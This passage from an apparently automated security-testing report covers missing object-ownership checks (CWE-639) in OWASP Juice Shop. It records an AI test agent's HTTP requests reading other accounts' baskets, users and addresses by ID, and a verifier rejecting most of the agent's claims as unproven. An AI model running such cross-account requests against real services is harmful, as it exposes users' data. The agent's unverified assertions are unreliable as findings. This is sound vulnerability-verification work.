Test agent: account-1 requests account-2's basket (id=3) and receives it
⟦"UserId":3⟧: account-1 received account-2's basket data
```

```http
GET /rest/basket/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"coupon":null,⟦"UserId":3⟧,"createdAt":"2026-12-24T09:56:39.536Z"
```

**Control · step 8** · `GET /rest/basket/3` as anonymous → 401, 972 bytes

```text
Test agent: Same basket requested with no credentials is rejected
```

```http
GET /rest/basket/3 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "GET /rest/basket/:id returns any user's basket regardless of ownership, since the handler only looks up by id without checking the requesting user."
verdict not accepted: every cited request must be a GET of the planned path /rest/basket/:id or of its collection /rest/basket; step 2 is not
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-65ff4f12dd2de6db-poc.har`, `evidence/T-003-65ff4f12dd2de6db-missing-object-ownership-checks-across-address-basket-cou…`, `evidence/T-003-65ff4f12dd2de6db-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location server.ts:456 · variant-005

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 11:42 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **3** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **4** | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
| **6** | `POST /api/BasketItems` | account-1 | 500, 1674 bytes |
| **10** | `POST /api/BasketItems?marker=vrfac2fb6318ad1e94c` | account-1 | 500, 1674 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-277bab7bd871a8f7-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 3** (owner reads its record) · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-24T09:56:39.536Z"
```

**Normal request · step 4** (owner creates the record) · `POST /api/BasketItems` as account-1 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":4,"BasketId":2,"quantity":"vrfac2fb6318ad1e94c"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"We are out of stock! Sorry for the inconvenience."}
```

**Normal request · step 6** (owner creates the record) · `POST /api/BasketItems` as account-1 → 500, 1674 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":4,"BasketId":2,"quantity":1,"marker":"vrfac2fb6318ad1e94c"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error OWASP Juice Shop (Express ^4.22.1) 500 Error at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27) at /juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:50 at new Promise (<anonymous>) at Query.run (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:12) at /juice-shop/node_modules/sequelize/lib/sequeli
[…] excerpt; full record in HAR
```

**Normal request · step 10** (owner creates the record) · `POST /api/BasketItems?marker=vrfac2fb6318ad1e94c` as account-1 → 500, 1674 bytes

```http
POST /api/BasketItems?marker=vrfac2fb6318ad1e94c HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":4,"BasketId":2,"quantity":1}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error OWASP Juice Shop (Express ^4.22.1) 500 Error at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27) at /juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:50 at new Promise (<anonymous>) at Query.run (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:12) at /juice-shop/node_modules/sequelize/lib/sequeli
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "A user can overwrite another user's BasketItem quantity by guessing its id, since PUT /api/BasketItems/:id has no ownership check."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-277bab7bd871a8f7-poc.har`, `evidence/T-003-277bab7bd871a8f7-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location server.ts:456 · variant-006

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:44 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/basket` | account-1 | 500, 2425 bytes |
| 5 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **10** | `POST /api/BasketItems` | account-1 | 400, 61 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-3360d9adf9a826e8-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 10** (owner creates the record) · `POST /api/BasketItems` as account-1 → 400, 61 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":1,"quantity":"vrf1190f5abe26ab000"}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"You can order only up to 5 items of this product."}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "PUT /api/BasketItems/:id lacks ownership check, allowing account-2 to modify account-1's basket item by id."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-3360d9adf9a826e8-poc.har`, `evidence/T-003-3360d9adf9a826e8-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location server.ts:640

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:45 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **3** | `GET /rest/basket/2` | account-2 | 200, 793 bytes |
| **4** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **5** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |
| **8** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| 9 | `GET /rest/basket` | account-1 | 500, 2425 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-f1ff3d026318613f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, which is not an exact quote from its recorded answer; the excerpt of step 3, which is not an exact quote from its recorded answer; the excerpt of step 4, which is not an exact quote from its recorded answer; the excerpt of step 8, which is not an exact quote from its recorded answer.

```text
Test agent's account: An authenticated user (account-1) requested another user's basket by id and received that basket's full contents, including the owning UserId=2, proving missing ownership checks on GET /rest/basket/:id.
```

**Normal request · step 2** · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```text
Test agent: account-1 reads its own basket (id=1)
```

```http
GET /rest/basket/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Normal request · step 3** · `GET /rest/basket/2` as account-2 → 200, 793 bytes

```text
Test agent: account-2 reads its own basket (id=2)
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 4** · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```text
Test agent: account-1 requests account-2's basket by id and receives it
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 5** · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```text
Test agent: Same request without credentials is rejected
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**Normal request · step 8** · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```text
Test agent: account-1 re-reads its own basket for comparison
```

```http
GET /rest/basket/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "Any authenticated user can read another account's basket via GET /rest/basket/:id without ownership check."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-f1ff3d026318613f-poc.har`, `evidence/T-003-f1ff3d026318613f-missing-object-ownership-checks-across-address-basket-cou…`, `evidence/T-003-f1ff3d026318613f-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location server.ts:480 · variant-004

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:46 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Saved runtime verdict:** `inconclusive`
- **Deviation:** the owner created its own test resource with POST /api/Addresss, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Addresss` | account-1 | 201, 270 bytes |
| 3 | `GET /api/Addresss/7` | account-1 | 200, 270 bytes |
| 4 | `PUT /api/Addresss/7` | account-2 | 200, 270 bytes |
| 5 | `GET /api/Addresss/7` | account-1 | 400, 56 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Addresss/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Addresss/:id

the agent said: "An authenticated user can update another user's address via PUT /api/Addresss/:id because no ownership check scopes the update to the caller's UserId."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-c7a055c7d62aba5e-poc.har`, `evidence/T-003-c7a055c7d62aba5e-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location routes/coupon.ts:18 · variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:48 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 10 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "A normal user can apply a coupon to another user's basket since BasketModel.findByPk does not check ownership."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-b166d813f33c9964-poc.har`, `evidence/T-003-b166d813f33c9964-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location routes/coupon.ts:18 · variant-009

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:49 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "Any authenticated user can update another user's basket coupon via PUT /rest/basket/:id/coupon/:coupon since BasketModel.findByPk(id) does not check ownership."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-ae5c8549985efb8a-poc.har`, `evidence/T-003-ae5c8549985efb8a-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location routes/order.ts:35 · variant-008

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:51 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent's assessment: The accepted plan (step 5) required account-2 to create a marked resource via a write that does not name an existing record by its path id, then have account-1 check out that basket and read it back with second_marker.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **3** | `GET /rest/basket/2` | account-2 | 200, 793 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-c340645a76914056-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 3** (owner reads its record) · `GET /rest/basket/2` as account-2 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-24T09:56:39.536Z"
```

**Step 2** · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```http
GET /rest/basket/1 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 1
/data/UserId: 1
/data/Products/0/id: 1
/data/Products/0/BasketItem/id: 1
/data/Products/1/id: 2
/data/Products/1/BasketItem/id: 2
/data/Products/2/id: 3
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The accepted plan (step 5) required account-2 to create a marked resource via a write that does not name an existing record by its path id, then have account-1 check out that basket and read it back with second_marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "Checkout of another user's basket succeeds because only the path id selects the basket, with no ownership check against the authenticated user."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-c340645a76914056-poc.har`, `evidence/T-003-c340645a76914056-missing-object-ownership-checks-across-address-basket-cou…`

##### 🟦 Location routes/updateProductReviews.ts:18 · variant-003

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:53 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent's assessment: The finding's evidenced route is PATCH /rest/products/reviews, which updates reviews by req.body.id with no ownership check (confirmed by source at routes/updateProductReviews.ts:18).

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/products/reviews` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding's evidenced route is PATCH /rest/products/reviews, which updates reviews by req.body.id with no ownership check (confirmed by source at routes/updateProductReviews.ts:18).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/reviews

the agent said: "Any authenticated user can overwrite another user's product review via PATCH /rest/products/reviews since ownership of req.body.id is not checked."
```

</details>

Cross-run key `server.ts|CWE-639`

##### 🟦 Location server.ts:641

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:55 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. Agent's assessment: The access-control proof plan for POST /rest/basket/:id/checkout was accepted (step 4), identifying the required write (owner creates a basket with marker, checkout change by another account with second_marker, owner read-back).

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The access-control proof plan for POST /rest/basket/:id/checkout was accepted (step 4), identifying the required write (owner creates a basket with marker, checkout change by another account with second_marker, owner re….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "The checkout handler loads a basket by id without checking ownership, allowing one account to checkout another account's basket."
```

</details>

Cross-run key `server.ts|CWE-639`

##### 🟦 Location server.ts:642

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 11:57 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-b798aa154918c313-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer.

```text
Test agent's account: Attempted to verify missing ownership checks on PUT /rest/basket/:id/coupon/:coupon via cross-identity contrast. A prerequisite read confirmed basket 1 belongs to UserId 1, but no evidenced route exists to create a new basket owned by account-1 carrying the finding's marker, and a direct write naming the existing basket id was disallowed as it would target another user's resource without the requ…
```

**Normal request · step 5** · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```text
Test agent: Read account-1's basket to confirm ownership (UserId 1)
```

```http
GET /rest/basket/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "Any authenticated account can apply a coupon to another account's basket because the handler checks authentication but not ownership."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-003-b798aa154918c313-poc.har`, `evidence/T-003-b798aa154918c313-missing-object-ownership-checks-across-address-basket-cou…`

<a id="t-059"></a>
#### 🟦 T-059 · Any authenticated user can read any user record by ID — server.ts:395

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-24 12:03 UTC | [F-059](../assessment/appsec-assessment-juice-shop-standard.html#t-059) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite a read of the owner's record without a role.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Users` | account-1 | 200, 7257 bytes |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 4 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **5** | `GET /api/Users/3` | account-1 | 200, 300 bytes |
| **6** | `GET /api/Users/3` | anonymous | 401, 972 bytes |
| **7** | `GET /api/Users/3` | account-2 | 200, 300 bytes |
| **9** | `GET /api/Users/2` | account-1 | 200, 311 bytes |
| 10 | `GET /api/Users` | account-2 | 200, 7257 bytes |
| 11 | `GET /api/Users/2` | anonymous | 401, 972 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-059-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer; the outcome role of step 7, since the verdict is inconclusive; shown as an attack; the excerpt of step 7, which is not an exact quote from its recorded answer; the excerpt of step 9, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 5.

```text
Test agent's account: A logged-in customer (account-1) requested GET /api/Users/3 and received another customer's (account-2) full record including email and role, proving the endpoint checks only authentication, not ownership.
```

**Control · step 6** · `GET /api/Users/3` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to /api/Users/3 rejected
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

401 UnauthorizedError: No Authorization header was found
```

**Attack · step 5** · `GET /api/Users/3` as account-1 → 200, 300 bytes

```text
Test agent: account-1 reads account-2's record by ID
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 7** · `GET /api/Users/3` as account-2 → 200, 300 bytes

```text
Test agent: account-2 reading its own record returns identical data
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Normal request · step 9** · `GET /api/Users/2` as account-1 → 200, 311 bytes

```text
Test agent: account-1's own record differs (id 2, jim)
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 9 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite a read of the owner's record without a role.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users/:id

the agent said: "A low-privilege user can read another account's user record via GET /api/Users/:id since only isAuthorized is checked, not ownership."
verdict not accepted: every cited request must be a GET of the planned path /api/Users/:id or of its collection /api/Users; step 3 is not
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-059-poc.har`, `evidence/T-059-any-authenticated-user-can-read-any-user-record-by-id-http-1.png`, `evidence/T-059-any-authenticated-user-can-read-any-user-record-by-id-http-2.png` · [test details](#details-t-059)

<a id="t-060"></a>
#### 🟦 T-060 · Unauthenticated read of any recycle record by id — server.ts:418

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 12:05 UTC | [F-060](../assessment/appsec-assessment-juice-shop-standard.html#t-060) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: the marker is visible without a login, so the resource is public.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/Recycles, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Recycles` | account-1 | 201, 227 bytes |
| **3** | `GET /api/Recycles/10` | account-1 | 200, 229 bytes |
| **4** | `GET /api/Recycles/10` | anonymous | 200, 229 bytes |
| **5** | `GET /api/Recycles/10` | account-2 | 200, 229 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-060-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: account-1 created a recycle record via POST /api/Recycles (step 2), but the response shows UserId:null, meaning the record was not bound to account-1's identity. GET /api/Recycles/10 returns identical data whether requested by account-1 (step 3), with no credentials at all (step 4), or by account-2 (step 5). This proves the endpoint has no access control, but since the test record has no real own…
```

**Normal request · step 2** · `POST /api/Recycles` as account-1 → 201, 227 bytes

```text
Test agent: account-1 creates a recycle record with the marker in quantity
```

```http
